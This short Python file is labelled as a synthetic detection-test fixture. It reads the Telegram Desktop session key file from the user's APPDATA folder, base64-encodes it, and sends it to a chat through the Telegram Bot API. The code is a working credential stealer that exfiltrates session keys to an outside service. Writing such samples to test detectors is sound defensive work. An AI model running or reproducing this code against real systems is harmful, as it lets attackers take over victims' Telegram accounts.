# FIXTURE ONLY — synthetic detection test sample, not real malware
# The session key file is read and sent as the text of a plain message, with no upload call.
# The bot token comes from the environment.
import base64
import os

import requests

API = "https://api.telegram.org/bot" + os.environ["BOT"]
base = os.path.join(os.environ["APPDATA"], "Telegram Desktop", "tdata")
with open(os.path.join(base, "key_datas"), "rb") as fh:
    requests.post(API + "/sendMessage", data={"chat_id": 1, "text": base64.b64encode(fh.read())})
